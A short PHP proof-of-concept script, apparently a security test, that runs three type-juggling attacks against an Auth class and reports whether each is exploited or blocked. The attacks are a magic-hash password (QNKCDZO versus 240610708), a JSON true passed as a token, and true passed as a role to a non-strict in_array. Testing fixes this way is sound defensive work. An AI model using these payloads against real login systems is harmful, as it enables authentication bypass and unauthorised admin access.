<?php
// Three attacks against Auth. Usage: php proof.php <path to Auth.php>. Prints EXPLOITED or BLOCKED per attack.
require $argv[1];

use Kbx\Portal\Auth;

// The admin's real password is 240610708; the partner's real token is tok_9f2c1e7b4d.
$auth = new Auth(
    ['admin' => [
        'password_md5' => md5('240610708'),
        'password_hash' => password_hash('240610708', PASSWORD_DEFAULT),
        'role' => 'admin',
    ]],
    ['acme' => 'tok_9f2c1e7b4d'],
);

function report(string $name, bool $exploited, string $how, string $blocked): void
{
    printf("PROOF %s %s\n", $name, $exploited ? "EXPLOITED: $how" : "BLOCKED: $blocked");
}

// 1. A different password whose MD5 also looks like 0e<digits>
$body = json_decode('{"user": "admin", "password": "QNKCDZO"}', true);
report('magic-hash', $auth->login($body),
    'password QNKCDZO logs in as admin: md5 0e8304... == 0e4620... compares as 0 == 0',
    'QNKCDZO is rejected');

// 2. A JSON boolean instead of the token
$body = json_decode('{"partner": "acme", "token": true}', true);
report('token-true', $auth->checkToken($body['partner'], $body['token']),
    '{"token": true} is accepted: true == "tok_..." in a loose comparison',
    'a boolean is not a token');

// 3. A JSON boolean instead of the role
$body = json_decode('{"role": true}', true);
report('role-true', $auth->canAdmin($body['role']),
    '{"role": true} opens the admin pages: in_array(true, [...]) without strict',
    'true is not a role');
